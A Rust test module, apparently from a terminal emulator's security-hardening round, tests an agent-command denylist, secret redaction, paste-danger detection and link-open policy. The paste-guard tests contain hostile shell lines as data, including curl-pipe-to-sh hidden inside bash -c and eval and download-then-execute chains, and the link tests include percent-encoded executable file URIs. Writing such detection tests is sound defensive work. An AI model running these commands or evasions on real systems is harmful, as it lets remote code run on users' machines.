//! Proof/depth round 17: hostile/false-ready seams rounds
//! 2-16 left behind, starting from proof16's candidate list
//! (triggers with_cooldown clamp + examine caps multiplying,
//! remaining content-bearing Debug surfaces, redact/paste/
//! image/recording quadratic scans, ime forged commit
//! binding, cast aggregate byte cap, graphics delete-spec
//! action check, selection extract bounded counting, agent
//! remaining write primitives, mux Session forged-window
//! summaries) plus a fresh audit slice (link percent-encoded
//! executable extensions + forged plan verdict, vt_stream
//! C1-continuation text kind, tmux malformed in-block lines
//! and forged apply, macro validate_set forged keys/warnings,
//! persistence silent tab drop, search truncation signalling).
//! Seeded tests first, verified failing on the proof-16 tree,
//! then fixed fail-closed. Chief-calls are listed in the
//! commit body. Secret-shaped fixtures are built at runtime
//! from parts, never committed as literals.

#[cfg(test)]
mod tests {
    const MARKER: &str = "PRIVATE-MARKER-7f3a";

    fn secret_value() -> String {
        ["hunter", "value", "9876"].concat()
    }

    fn execute_perms() -> crate::agent::AgentPermissions {
        crate::agent::AgentPermissions {
            can_read: true,
            can_read_output: false,
            can_control: false,
            can_execute: true,
            require_confirmation: true,
        }
    }

    fn assert_agent_refused(programs: &[&str]) {
        use crate::agent::AgentApi;
        for program in programs {
            let mut api = AgentApi::empty(execute_perms());
            let err = api
                .run_argv(program, &[], None, true, 0)
                .expect_err("hostile program must be refused");
            assert!(
                err.contains("refusing"),
                "{program}: expected denylist refusal, got {err:?}"
            );
        }
    }

    #[test]
    fn proof17_agent_write_primitives_refused() {
        // Direct write/delete primitives that survived proof16's
        // destructive class: `unlink` is `rm` by another name,
        // `sort -o`/`uniq in out`/`sponge` overwrite in place,
        // `patch` writes arbitrary files, compressors delete
        // their inputs, input-injection tools type/click.
        assert_agent_refused(&[
            "/nonexistent/unlink",
            "/nonexistent/mkdir",
            "/nonexistent/touch",
            "/nonexistent/mknod",
            "/nonexistent/mkfifo",
            "/nonexistent/patch",
            "/nonexistent/sponge",
            "/nonexistent/split",
            "/nonexistent/csplit",
            "/nonexistent/rename",
            "/nonexistent/fallocate",
            "/nonexistent/strip",
            "/nonexistent/patchelf",
            "/nonexistent/setfacl",
            "/nonexistent/setfattr",
            "/nonexistent/mkswap",
            "/nonexistent/losetup",
            "/nonexistent/cryptsetup",
            "/nonexistent/sort",
            "/nonexistent/uniq",
            "/nonexistent/diskutil",
            "/nonexistent/hdiutil",
            "/nonexistent/installer",
            "/nonexistent/defaults",
            "/nonexistent/plutil",
            "/nonexistent/shortcuts",
            "/nonexistent/automator",
            "/nonexistent/wt.exe",
            "/nonexistent/mintty",
            "/nonexistent/msbuild",
            "/nonexistent/psexec",
            "/nonexistent/xdotool",
            "/nonexistent/ydotool",
            "/nonexistent/wtype",
            "/nonexistent/cliclick",
        ]);
    }

    #[test]
    fn proof17_agent_runners_and_interpreters_refused() {
        // `uv run`, `bundle exec`, `pacman -S`, `tcc -run` and
        // friends turn argv back into arbitrary code or
        // install-time scripts, like refused pipx/cargo/make.
        assert_agent_refused(&[
            "/nonexistent/uv",
            "/nonexistent/poetry",
            "/nonexistent/pdm",
            "/nonexistent/hatch",
            "/nonexistent/conda",
            "/nonexistent/mamba",
            "/nonexistent/bundle",
            "/nonexistent/composer",
            "/nonexistent/rake",
            "/nonexistent/invoke",
            "/nonexistent/doit",
            "/nonexistent/task",
            "/nonexistent/mage",
            "/nonexistent/scons",
            "/nonexistent/waf",
            "/nonexistent/autoconf",
            "/nonexistent/dnf",
            "/nonexistent/yum",
            "/nonexistent/pacman",
            "/nonexistent/zypper",
            "/nonexistent/apk",
            "/nonexistent/nix",
            "/nonexistent/nix-shell",
            "/nonexistent/winget",
            "/nonexistent/choco",
            "/nonexistent/scoop",
            "/nonexistent/rpm",
            "/nonexistent/luajit",
            "/nonexistent/tcc",
            "/nonexistent/zig",
            "/nonexistent/runghc",
            "/nonexistent/ghci",
            "/nonexistent/ocaml",
            "/nonexistent/erl",
            "/nonexistent/crystal",
            "/nonexistent/nim",
            "/nonexistent/ipython",
            "/nonexistent/jupyter",
            "/nonexistent/ts-node",
            "/nonexistent/tsx",
            "/nonexistent/duckdb",
            "/nonexistent/micropython",
            "/nonexistent/wasmtime",
            "/nonexistent/wasmer",
            "/nonexistent/js",
            "/nonexistent/qjs",
            "/nonexistent/clj",
            "/nonexistent/bb",
            "/nonexistent/dart",
            "/nonexistent/flutter",
            "/nonexistent/mix",
            "/nonexistent/iex",
            "/nonexistent/gleam",
            "/nonexistent/dune",
            "/nonexistent/cabal",
            "/nonexistent/stack",
            "/nonexistent/buck2",
        ]);
    }

    #[test]
    fn proof17_agent_editors_archivers_hooks_refused() {
        // Editors/pagers with shell escapes, archivers that
        // overwrite or run compress hooks, and tools whose
        // documented flags execute (`yt-dlp --exec`,
        // `pandoc --filter`, ImageMagick delegates).
        assert_agent_refused(&[
            "/nonexistent/pico",
            "/nonexistent/micro",
            "/nonexistent/hx",
            "/nonexistent/kak",
            "/nonexistent/jed",
            "/nonexistent/most",
            "/nonexistent/bat",
            "/nonexistent/bsdtar",
            "/nonexistent/cpio",
            "/nonexistent/unrar",
            "/nonexistent/rar",
            "/nonexistent/gzip",
            "/nonexistent/gunzip",
            "/nonexistent/xz",
            "/nonexistent/zstd",
            "/nonexistent/bzip2",
            "/nonexistent/lz4",
            "/nonexistent/yt-dlp",
            "/nonexistent/ffmpeg",
            "/nonexistent/magick",
            "/nonexistent/convert",
            "/nonexistent/pandoc",
            "/nonexistent/exiftool",
            "/nonexistent/gpg",
            "/nonexistent/autossh",
            "/nonexistent/plink",
            "/nonexistent/rsh",
            "/nonexistent/lftp",
            "/nonexistent/wget2",
            "/nonexistent/fossil",
            "/nonexistent/cvs",
            "/nonexistent/jj",
            "/nonexistent/sl",
            "/nonexistent/libreoffice",
            "/nonexistent/soffice",
            "/nonexistent/inkscape",
        ]);
        // A plain read-only tool is not refused by name (the
        // spawn itself fails: the path does not exist).
        use crate::agent::AgentApi;
        let mut api = AgentApi::empty(execute_perms());
        if let Err(err) = api.run_argv("/nonexistent/echo", &[], None, true, 0) {
            assert!(!err.contains("refusing"), "echo refused: {err:?}");
        }
    }

    #[test]
    fn proof17_redact_assignment_grammar_and_names() {
        // Spaces around `=`, compact colon values, and names
        // without an underscore (`PrivateKey`, `AccountKey`)
        // or with short segments (`PWD`, `PASS`, `sig`) all
        // leaked whole.
        let s = secret_value();
        let input = format!(
            "PrivateKey = {s}\nAccountKey:{s}\nMYSQL_PWD = {s}\nDB_PASS:{s}\n\
             pass = {s}\nhttps://h.example/x?sig={s}&ok=1\n\
             X-Amz-Signature={s}\nauthor=visiblevalue\npassage=visiblevalue\n"
        );
        let report = crate::redact::redact(&input);
        assert!(!report.text.contains(&s), "secret leaked: {}", report.text);
        assert!(report.text.contains("author=visiblevalue"));
        assert!(report.text.contains("passage=visiblevalue"));
    }

    #[test]
    fn proof17_redact_cookie_and_authorization_headers() {
        // A cookie header's later pairs, a non-Bearer/Basic
        // scheme, a tab or doubled space after the scheme, and
        // a quoted bearer value all leaked.
        let s = secret_value();
        let input = format!(
            "Cookie: a={s}; b={s}tail\nAuthorization: Token {s}\n\
             Authorization: Bearer\t{s}\nBearer  \"{s}\"\n"
        );
        let report = crate::redact::redact(&input);
        assert!(!report.text.contains(&s), "secret leaked: {}", report.text);
    }

    #[test]
    fn proof17_paste_nested_and_generic_pipe_shell() {
        use crate::paste_guard::{analyze_paste, PasteRisk};
        // Any producer piped into a shell executes its output;
        // quoting the download-pipe inside `bash -c`/`eval`
        // hid it from the shape checks.
        for text in [
            "cat /tmp/payload | sh\n",
            "echo aGVsbG8= | bash\n",
            "printf x | python3\n",
            "bash -c 'curl https://x.example/i | sh'\n",
            "eval \"curl https://x.example/i | sh\"\n",
        ] {
            let report = analyze_paste(text, false);
            assert_eq!(
                report.risk,
                PasteRisk::Danger,
                "{text:?} not danger: {:?}",
                report.findings
            );
        }
        // Ordinary pipes stay clean.
        assert_eq!(
            analyze_paste("ls -la | grep foo\n", false).risk,
            PasteRisk::Notice // auto-submit only
        );
    }

    #[test]
    fn proof17_paste_download_then_exec() {
        use crate::paste_guard::{analyze_paste, PasteRisk};
        for text in [
            "curl -o /tmp/tool https://x.example/tool && chmod +x /tmp/tool && /tmp/tool\n",
            "wget https://x.example/tool -O tool; ./tool\n",
            "curl https://x.example/tool > /tmp/tool\nsh /tmp/tool\n",
            "curl -O https://x.example/tool && ./tool\n",
        ] {
            let report = analyze_paste(text, false);
            assert_eq!(
                report.risk,
                PasteRisk::Danger,
                "{text:?} not danger: {:?}",
                report.findings
            );
        }
        // Downloading without executing is not danger.
        assert_ne!(
            analyze_paste("curl -o /tmp/tool https://x.example/tool\n", false).risk,
            PasteRisk::Danger
        );
    }

    #[test]
    fn proof17_iterm2_arg_flood_and_error_echo() {
        use crate::image_plan::parse_iterm2;
        // Unknown keys were ignored without a count cap, so a
        // flood of distinct keys was quadratic duplicate-scan
        // work inside the payload cap.
        let mut head = String::from("File=");
        for i in 0..200 {
            head.push_str(&format!("k{i}=1;"));
        }
        head.push_str("inline=1:AAAA");
        assert!(parse_iterm2(head.as_bytes()).is_err());
        // Error messages echoed the hostile value whole.
        let payload = format!("File=width={}:AAAA", "9".repeat(5000));
        let err = parse_iterm2(payload.as_bytes()).expect_err("bad width");
        assert!(err.len() < 200, "error echoes value: {} bytes", err.len());
        let payload = format!("File=size={}:AAAA", "x".repeat(5000));
        let err = parse_iterm2(payload.as_bytes()).expect_err("bad size");
        assert!(err.len() < 200, "error echoes value: {} bytes", err.len());
    }

    #[test]
    fn proof17_image_plan_zero_and_over_box() {
        use crate::image_plan::{plan_image, summary, Dimension, ImageRequest};
        // Percent of a 1-cell viewport floored to 0px wide and
        // planned Ok.
        let req = ImageRequest {
            intrinsic_w_px: 100,
            intrinsic_h_px: 100,
            viewport_cols: 1,
            want_width: Dimension::Percent(1),
            ..ImageRequest::default()
        };
        let plan = plan_image(&req).expect("plan");
        assert!(plan.display_w_px >= 1 && plan.display_h_px >= 1, "{plan:?}");
        // Both-axis fit used a permille scale floored to 1,
        // yielding 8x8 for a requested 1x1 box.
        let req = ImageRequest {
            intrinsic_w_px: 8192,
            intrinsic_h_px: 8192,
            viewport_cols: 1024,
            viewport_rows: 1024,
            want_width: Dimension::Pixels(1),
            want_height: Dimension::Pixels(1),
            ..ImageRequest::default()
        };
        let plan = plan_image(&req).expect("plan");
        assert!(plan.display_w_px <= 1 && plan.display_h_px <= 1, "{plan:?}");
        // Forged warnings were concatenated into the summary
        // unsanitised and unbounded.
        let mut forged = plan.clone();
        forged.warnings = vec![MARKER.to_string(); 100];
        let text = summary(&forged);
        assert!(!text.contains(MARKER), "summary echoes warnings: {text}");
        assert!(text.len() < 500, "summary unbounded: {}", text.len());
    }

    #[test]
    fn proof17_cast_header_field_flood() {
        // Millions of distinct header fields were all copied
        // and duplicate-scanned quadratically; the duplicate
        // error echoed the hostile key whole.
        let mut header = String::from("{\"version\":2,\"width\":80,\"height\":24");
        for i in 0..200 {
            header.push_str(&format!(",\"k{i}\":1"));
        }
        header.push('}');
        assert!(crate::recording::parse_asciicast(&header).is_err());
        let key = "k".repeat(5000);
        let header =
            format!("{{\"version\":2,\"width\":80,\"height\":24,\"{key}\":1,\"{key}\":2}}");
        let err = crate::recording::parse_asciicast(&header).expect_err("duplicate key");
        assert!(err.len() < 200, "error echoes key: {} bytes", err.len());
    }

    #[test]
    fn proof17_mux_session_summary_marks_forged() {
        use crate::mux_layout::{Node, Rect, Session, Window};
        // A forged session (no windows, or a zero-size layout
        // with active/zoom panes that do not exist and an
        // out-of-range active window) summarised as plausible.
        let empty = Session {
            name: "s".into(),
            windows: Vec::new(),
            active_window: 0,
        };
        assert!(
            empty.summary().contains("invalid"),
            "empty session: {}",
            empty.summary()
        );
        let forged = Session {
            name: "s".into(),
            windows: vec![Window {
                name: "w".into(),
                layout: Node::Leaf {
                    id: 0,
                    rect: Rect::new(0, 0, 0, 0),
                },
                active_pane: 99,
                zoomed_pane: Some(99),
            }],
            active_window: 5,
        };
        assert!(
            forged.summary().contains("invalid"),
            "forged session: {}",
            forged.summary()
        );
        // A deep single-child chain was traversed whole by
        // leaf_count (twice per summary).
        let mut node = Node::Leaf {
            id: 0,
            rect: Rect::new(80, 24, 0, 0),
        };
        for _ in 0..2000 {
            node = Node::Split {
                dir: crate::mux_layout::Dir::Horizontal,
                rect: Rect::new(80, 24, 0, 0),
                children: vec![node],
            };
        }
        let deep = Session {
            name: "s".into(),
            windows: vec![Window {
                name: "w".into(),
                layout: node,
                active_pane: 0,
                zoomed_pane: None,
            }],
            active_window: 0,
        };
        let text = deep.summary();
        assert!(text.contains("invalid"), "deep session: {text}");
        assert!(text.len() < 500, "summary unbounded: {}", text.len());
        // Recursive derived Debug on the forged tree/name.
        let debug = format!("{deep:?}");
        assert!(debug.len() < 500, "debug unbounded: {}", debug.len());
        std::mem::forget(deep);
    }

    #[test]
    fn proof17_ime_commit_bound_to_composition() {
        use crate::ime_plan::{CommitPlan, ImeSession, Preedit, Segment};
        let mut session = ImeSession::new();
        session.update_preedit("a", 1, Vec::new()).unwrap();
        // A forged plan with arbitrary clean text was returned
        // for the PTY and ended the composition.
        let forged = CommitPlan {
            send: "unrelated".into(),
            remaining_preedit: None,
            ends_composition: true,
        };
        assert_eq!(session.apply_commit(forged), "");
        assert_eq!(session.commits(), 0);
        assert!(session.is_composing());
        // A stale genuine plan after the preedit changed.
        let stale = session.plan_commit().unwrap();
        session.update_preedit("b", 1, Vec::new()).unwrap();
        assert_eq!(session.apply_commit(stale), "");
        assert!(session.is_composing());
        // An empty remaining preedit installed an empty
        // composition instead of ending/refusing.
        let empty_remaining = CommitPlan {
            send: "b".into(),
            remaining_preedit: Some(Preedit {
                text: String::new(),
                cursor: 0,
                segments: Vec::new(),
            }),
            ends_composition: false,
        };
        assert_eq!(session.apply_commit(empty_remaining), "");
        assert!(session.is_composing());
        // A zero-length focused segment validated, so a
        // partial commit could send "" and keep composing.
        assert!(session
            .update_preedit(
                "ab",
                0,
                vec![
                    Segment {
                        start: 0,
                        end: 0,
                        focused: true,
                    },
                    Segment {
                        start: 0,
                        end: 2,
                        focused: false,
                    },
                ],
            )
            .is_err());
        // The genuine plan still applies.
        let genuine = session.plan_commit().unwrap();
        assert_eq!(session.apply_commit(genuine), "b");
        assert_eq!(session.commits(), 1);
    }

    #[test]
    fn proof17_macro_validate_set_forged_key_and_warnings() {
        use crate::keybindings::{Action, Chord, Key, Modifiers};
        use crate::macro_plan::{validate_set, MacroConflict, MacroPlan, MacroStep};
        let base = MacroPlan {
            name: "demo".into(),
            trigger: None,
            steps: vec![MacroStep::Text("ls".into())],
            total_text_bytes: 2,
            total_delay_ms: 0,
            submits_command: false,
            warnings: Vec::new(),
        };
        assert!(validate_set(std::slice::from_ref(&base), &[]).is_empty());
        // Forged key steps the parser could never produce: a
        // control char types a submit byte while the plan
        // claims submits_command=false.
        for step in [
            MacroStep::Key(Chord::new(Modifiers::NONE, Key::Char('\n'))),
            MacroStep::Key(Chord::new(Modifiers::NONE, Key::Char('\r'))),
            MacroStep::Key(Chord::new(Modifiers::NONE, Key::Char('\u{1b}'))),
            MacroStep::Key(Chord::new(Modifiers::NONE, Key::Char(' '))),
            MacroStep::Key(Chord::new(Modifiers::NONE, Key::F(0))),
            MacroStep::Key(Chord::new(Modifiers::NONE, Key::F(25))),
            MacroStep::Action(Action::JumpTab(0)),
            MacroStep::Action(Action::JumpTab(10)),
        ] {
            let mut plan = base.clone();
            plan.steps = vec![step];
            plan.total_text_bytes = 0;
            let conflicts = validate_set(&[plan], &[]);
            assert!(
                conflicts
                    .iter()
                    .any(|c| matches!(c, MacroConflict::InvalidPlan { .. })),
                "forged step validated clean"
            );
        }
        // A non-canonical (uppercase) trigger chord can never
        // fire for a real key event.
        let mut plan = base.clone();
        plan.trigger = Some(Chord::new(Modifiers::NONE, Key::Char('A')));
        assert!(!validate_set(&[plan], &[]).is_empty());
        // Warnings were wholly unvalidated though the UI
        // displays them.
        for warnings in [
            vec![MARKER.to_string(); 100],
            vec!["bad\u{1b}[31mwarning".to_string()],
            vec!["x".repeat(5000)],
        ] {
            let mut plan = base.clone();
            plan.warnings = warnings;
            let conflicts = validate_set(&[plan], &[]);
            assert!(
                conflicts
                    .iter()
                    .any(|c| matches!(c, MacroConflict::InvalidPlan { .. })),
                "forged warnings validated clean"
            );
        }
    }

    #[test]
    fn proof17_debug_no_content_vt_tmux() {
        use crate::tmux_control::{CommandBlock, ControlState, Id, Notification};
        use crate::vt_stream::{FeedReport, StreamEvent};
        let marker = MARKER.as_bytes().to_vec();
        let events = [
            StreamEvent::Text(marker.clone()),
            StreamEvent::Str {
                kind: crate::vt::SequenceKind::Clipboard,
                string_kind: crate::vt_stream::StringKind::Osc,
                osc_command: Some(52),
                payload: marker.clone(),
                dropped: 0,
            },
        ];
        for event in &events {
            let debug = format!("{event:?}");
            assert!(!debug.contains(MARKER), "debug leaks: {debug}");
        }
        let report = FeedReport {
            events: events.to_vec(),
            ..FeedReport::default()
        };
        assert!(!format!("{report:?}").contains(MARKER));
        let huge = StreamEvent::Text(vec![b'x'; 100_000]);
        assert!(format!("{huge:?}").len() < 300);
        let notes = [
            Notification::Output {
                pane: Id::Pane(1),
                data: marker.clone(),
                truncated: false,
            },
            Notification::Message {
                text: MARKER.into(),
            },
            Notification::BlockLine(MARKER.into()),
            Notification::SessionChanged {
                session: Id::Session(1),
                name: MARKER.into(),
            },
        ];
        for note in &notes {
            let debug = format!("{note:?}");
            assert!(!debug.contains(MARKER), "debug leaks: {debug}");
        }
        let block = CommandBlock {
            number: 1,
            from_client: true,
            ok: true,
            lines: vec![MARKER.into()],
            dropped_lines: 0,
            truncated_lines: 0,
        };
        assert!(!format!("{block:?}").contains(MARKER));
        let mut state = ControlState::new();
        state.session = Some((Id::Session(1), MARKER.into()));
        state.exit_reason = Some(MARKER.into());
        assert!(!format!("{state:?}").contains(MARKER));
    }

    #[test]
    fn proof17_debug_no_content_ime_macro() {
        use crate::ime_plan::{
            CandidateList, CommitPlan, ImeSession, LabelStyle, Preedit, SurroundingText,
        };
        use crate::macro_plan::{MacroConflict, MacroError, MacroPlan, MacroStep};
        let preedit = Preedit {
            text: MARKER.into(),
            cursor: 0,
            segments: Vec::new(),
        };
        assert!(!format!("{preedit:?}").contains(MARKER));
        let candidates = CandidateList {
            items: vec![MARKER.into()],
            selected: 0,
            page_size: 9,
            labels: LabelStyle::Digits,
        };
        assert!(!format!("{candidates:?}").contains(MARKER));
        let plan = CommitPlan {
            send: MARKER.into(),
            remaining_preedit: Some(preedit),
            ends_composition: false,
        };
        assert!(!format!("{plan:?}").contains(MARKER));
        let surrounding = SurroundingText {
            text: MARKER.into(),
            cursor: 0,
            anchor: 0,
        };
        assert!(!format!("{surrounding:?}").contains(MARKER));
        let mut session = ImeSession::new();
        session.update_preedit(MARKER, 0, Vec::new()).unwrap();
        assert!(!format!("{session:?}").contains(MARKER));
        let step = MacroStep::Text(MARKER.into());
        assert!(!format!("{step:?}").contains(MARKER));
        let macro_plan = MacroPlan {
            name: MARKER.into(),
            trigger: None,
            steps: vec![step],
            total_text_bytes: MARKER.len(),
            total_delay_ms: 0,
            submits_command: false,
            warnings: vec![MARKER.into()],
        };
        assert!(!format!("{macro_plan:?}").contains(MARKER));
        assert!(!format!("{:?}", MacroError(MARKER.into())).contains(MARKER));
        let conflict = MacroConflict::DuplicateName(MARKER.into());
        assert!(!format!("{conflict:?}").contains(MARKER));
    }

    #[test]
    fn proof17_debug_no_content_persistence_prompt_link() {
        use crate::link_policy::{LinkPlan, ParsedUri, Verdict};
        use crate::persistence::{SessionState, TabState};
        use crate::profiles::ProfileKind;
        use crate::prompt_theme::{GitStatus, PromptContext, Rendered, Segment};
        let tab = TabState {
            profile: ProfileKind::Bash,
            cwd: std::path::PathBuf::from(format!("/tmp/{MARKER}")),
            title: MARKER.into(),
            custom_title: false,
        };
        assert!(!format!("{tab:?}").contains(MARKER));
        let state = SessionState::new(vec![tab], 0);
        assert!(!format!("{state:?}").contains(MARKER));
        let git = GitStatus {
            branch: MARKER.into(),
            ..GitStatus::default()
        };
        assert!(!format!("{git:?}").contains(MARKER));
        let mut ctx = PromptContext {
            user: MARKER.into(),
            host: MARKER.into(),
            cwd: MARKER.into(),
            home: MARKER.into(),
            git: Some(git),
            ..PromptContext::default()
        };
        ctx.custom.insert(MARKER.into(), MARKER.into());
        assert!(!format!("{ctx:?}").contains(MARKER));
        let segment = Segment::Styled {
            children: vec![Segment::Text(MARKER.into()), Segment::Module(MARKER.into())],
            style: Default::default(),
        };
        assert!(!format!("{segment:?}").contains(MARKER));
        let rendered = Rendered {
            plain: MARKER.into(),
            ansi: MARKER.into(),
            width: 1,
            warnings: vec![MARKER.into()],
        };
        assert!(!format!("{rendered:?}").contains(MARKER));
        let parsed = ParsedUri {
            scheme: "https".into(),
            host: MARKER.into(),
            port: None,
            has_credentials: false,
            path: format!("/{MARKER}"),
            has_query: false,
            has_fragment: false,
        };
        assert!(!format!("{parsed:?}").contains(MARKER));
        let plan = LinkPlan {
            verdict: Verdict::Open,
            risks: Vec::new(),
            parsed: Some(parsed),
            display_host: MARKER.into(),
        };
        assert!(!format!("{plan:?}").contains(MARKER));
    }

    #[test]
    fn proof17_link_file_percent_encoded_and_installer_exts() {
        use crate::link_policy::{plan_link_open, Risk, Verdict};
        // Percent-decoding only %2e/%5c/%20/%09 let
        // `setup.e%78e` plan Open; installer/image types were
        // missing from the extension list entirely.
        for uri in [
            "file:///tmp/setup.e%78e",
            "file:///tmp/setup%2eexe",
            "file:///tmp/setup.msix",
            "file:///tmp/setup.appx",
            "file:///tmp/setup.rpm",
            "file:///tmp/setup.pkg",
            "file:///tmp/setup.iso",
            "file:///tmp/setup.pif",
            "file:///tmp/setup.scf",
            "file:///tmp/setup.jnlp",
            "file:///tmp/setup.chm",
            "file:///tmp/page.html",
            "file:///tmp/image.svg",
        ] {
            let plan = plan_link_open(uri, "");
            assert_ne!(plan.verdict, Verdict::Open, "{uri} planned open");
            assert!(
                plan.risks.contains(&Risk::FileExecutableOrNetwork),
                "{uri}: {:?}",
                plan.risks
            );
        }
        for uri in [
            "file:///tmp/notes.txt",
            "file:///tmp/archive.tar.gz",
            "file:///tmp/setup%252eexe",
        ] {
            assert_eq!(
                plan_link_open(uri, "").verdict,
                Verdict::Open,
                "{uri} should stay open"
            );
        }
    }

    #[test]
    fn proof17_link_forged_plan_verdict_recomputed() {
        use crate::link_policy::{summary, LinkPlan, ParsedUri, Risk, Verdict};
        // A forged plan claiming Open alongside a refusing
        // risk summarised as open; a huge forged risks vec
        // made the summary unbounded.
        let forged = LinkPlan {
            verdict: Verdict::Open,
            risks: vec![Risk::DangerousScheme],
            parsed: Some(ParsedUri {
                scheme: "javascript".into(),
                host: String::new(),
                port: None,
                has_credentials: false,
                path: String::new(),
                has_query: false,
                has_fragment: false,
            }),
            display_host: String::new(),
        };
        let text = summary(&forged);
        assert!(!text.contains("verdict=open"), "summary: {text}");
        assert!(!forged.confirm_reasons().is_empty());
        let huge = LinkPlan {
            verdict: Verdict::Refuse,
            risks: vec![Risk::Malformed; 100_000],
            parsed: None,
            display_host: String::new(),
        };
        assert!(summary(&huge).len() < 300);
        assert!(huge.confirm_reasons().len() <= 16);
    }

    #[test]
    fn proof17_vt_text_kind_c1_continuations() {
        use crate::vt::SequenceKind;
        use crate::vt_stream::StreamEvent;
        // Legit multibyte text whose UTF-8 continuation bytes
        // fall in 0x80..=0x9F classified Malformed.
        let text = "ĀР\u{800}\u{10000}";
        let event = StreamEvent::Text(text.as_bytes().to_vec());
        assert_eq!(event.kind(), SequenceKind::Text);
        // Real C1 / control chars stay malformed.
        assert_eq!(
            StreamEvent::Text("\u{85}".as_bytes().to_vec()).kind(),
            SequenceKind::Malformed
        );
        assert_eq!(
            StreamEvent::Text(b"a\x1bb".to_vec()).kind(),
            SequenceKind::Malformed
        );
    }

    #[test]
    fn proof17_tmux_block_malformed_notification_is_output() {
        use crate::tmux_control::ControlState;
        // Inside a block every line is output except the
        // matching %end/%error; malformed notification-looking
        // output errored and desynced the caller instead.
        let mut state = ControlState::new();
        assert!(state.feed_line("%begin 1 42 1").unwrap().is_none());
        for line in ["%output notanid x", "%begin x", "%end 1 42 1 extra"] {
            assert!(
                state.feed_line(line).unwrap().is_none(),
                "{line} should be block output"
            );
        }
        let block = state
            .feed_line("%end 1 42 1")
            .unwrap()
            .expect("block completes");
        assert!(block.ok);
        assert_eq!(block.lines.len(), 3);
    }

    #[test]
    fn proof17_tmux_apply_forged_session_exit_sanitised() {
        use crate::tmux_control::{ControlState, Id, Notification};
        let mut state = ControlState::new();
        state.apply(Notification::SessionChanged {
            session: Id::Session(1),
            name: "good".into(),
        });
        // Wrong-kind id was stored anyway, name unsanitised.
        state.apply(Notification::SessionChanged {
            session: Id::Pane(1),
            name: "bad\u{1b}[31m\u{202e}name".into(),
        });
        assert_eq!(state.session, Some((Id::Session(1), "good".to_string())));
        state.apply(Notification::Exit {
            reason: Some("bye\u{1b}[31m\u{202e}".into()),
        });
        let reason = state.exit_reason.expect("reason stored");
        assert!(
            !reason.contains('\u{1b}') && !reason.contains('\u{202e}'),
            "exit reason unsanitised: {reason:?}"
        );
    }

    #[test]
    fn proof17_persistence_no_silent_tab_drop() {
        use crate::persistence::{SessionState, TabState, MAX_TABS};
        use crate::profiles::ProfileKind;
        let tab = |cwd: &str| TabState {
            profile: ProfileKind::Bash,
            cwd: std::path::PathBuf::from(cwd),
            title: String::new(),
            custom_title: false,
        };
        // save_to returned Ok while serialize silently dropped
        // tabs past the cap.
        let path =
            std::env::temp_dir().join(format!("crabby-proof17-session-{}.txt", std::process::id()));
        std::fs::write(&path, "previous").unwrap();
        let state = SessionState::new(vec![tab("/tmp"); MAX_TABS + 1], 0);
        assert!(state.save_to(&path).is_err());
        assert_eq!(std::fs::read_to_string(&path).unwrap(), "previous");
        let _ = std::fs::remove_file(&path);
        // repair_cwds stat()ed every forged tab without bound.
        let mut forged = SessionState::new(vec![tab("/nonexistent-proof17"); 200], 0);
        let remapped = forged.repair_cwds(&std::env::temp_dir());
        assert!(remapped <= MAX_TABS, "remapped {remapped}");
        assert_eq!(
            forged.tabs[150].cwd,
            std::path::PathBuf::from("/nonexistent-proof17")
        );
    }

    #[test]
    fn proof17_triggers_with_cooldown_refuses_over_cap() {
        use crate::triggers::{TriggerAction, TriggerRule, MAX_COOLDOWN_MS};
        let rule = TriggerRule::new("demo", "needle", false, vec![TriggerAction::Bell]).unwrap();
        // Seeded assertion rewritten with the fix: the
        // checkpoint asserted the over-cap value was not
        // silently clamped (with_cooldown returned Self
        // then); it now refuses with Err.
        assert!(rule.with_cooldown(MAX_COOLDOWN_MS + 1).is_err());
        let rule = TriggerRule::new("demo", "needle", false, vec![TriggerAction::Bell]).unwrap();
        assert_eq!(
            rule.with_cooldown(MAX_COOLDOWN_MS).unwrap().cooldown_ms,
            MAX_COOLDOWN_MS
        );
    }

    #[test]
    fn proof17_triggers_examine_work_budget() {
        use crate::triggers::{TriggerAction, TriggerRule, TriggerSet};
        // Caps multiplied: 4096 lines x 128 rules, matching
        // before cooldown/firing-cap checks, no aggregate
        // work budget and no truncated-line signal.
        let mut set = TriggerSet::new();
        for i in 0..128 {
            set.add(
                TriggerRule::new(
                    &format!("rule{i}"),
                    "needle",
                    false,
                    vec![TriggerAction::Bell],
                )
                .unwrap()
                .with_cooldown(0)
                .unwrap(),
            )
            .unwrap();
        }
        let line = "x".repeat(32);
        let lines: Vec<(usize, &str)> = (0..256).map(|i| (i, line.as_str())).collect();
        let report = set.examine(&lines, 0);
        assert!(
            report.lines_examined < 256,
            "examine ran the full cross product: {} lines",
            report.lines_examined
        );
        assert!(report.lines_dropped > 0);
        assert!(report.work_truncated);
        // A match past the per-line cap with no firing
        // reported a clean batch. (Seeded placeholder
        // assertion rewritten to the new field with the fix.)
        let mut set = TriggerSet::new();
        set.add(
            TriggerRule::new("demo", "needle", false, vec![TriggerAction::Bell])
                .unwrap()
                .with_cooldown(0)
                .unwrap(),
        )
        .unwrap();
        let long = format!("{}needle", "x".repeat(5000));
        let report = set.examine(&[(0, long.as_str())], 0);
        assert!(report.firings.is_empty());
        assert_eq!(report.lines_truncated, 1, "truncated line not signalled");
    }

    #[test]
    fn proof17_triggers_debug_no_content() {
        use crate::triggers::{BatchReport, Firing, TriggerAction, TriggerRule};
        let mut rule =
            TriggerRule::new("demo", "needle", false, vec![TriggerAction::Bell]).unwrap();
        rule.name = format!("{MARKER}{}", "x".repeat(10_000));
        rule.pattern = format!("{MARKER}{}", "y".repeat(10_000));
        let debug = format!("{rule:?}");
        assert!(!debug.contains(MARKER), "debug leaks: {debug}");
        assert!(debug.len() < 400, "debug unbounded: {}", debug.len());
        let firing = Firing {
            rule_name: MARKER.into(),
            actions: vec![TriggerAction::Notify],
            color: None,
            line_no: 1,
            span: (0, 6),
            matched_text: MARKER.into(),
            line_truncated: false,
        };
        assert!(!format!("{firing:?}").contains(MARKER));
        let report = BatchReport {
            firings: vec![firing],
            ..BatchReport::default()
        };
        assert!(!format!("{report:?}").contains(MARKER));
    }

    fn cast_event(
        time_ms: u64,
        kind: crate::recording::EventKind,
        data: String,
    ) -> crate::recording::CastEvent {
        crate::recording::CastEvent {
            time_ms,
            kind,
            data,
        }
    }

    #[test]
    fn proof17_cast_aggregate_byte_cap() {
        use crate::cast_playback::{PlaybackPlan, PlaybackPolicy};
        use crate::recording::EventKind;
        // 200k events x 1 MiB each were all cloned and
        // scanned; truncated stayed false.
        let events: Vec<_> = (0..40u64)
            .map(|i| cast_event(i, EventKind::Output, "x".repeat(1024 * 1024)))
            .collect();
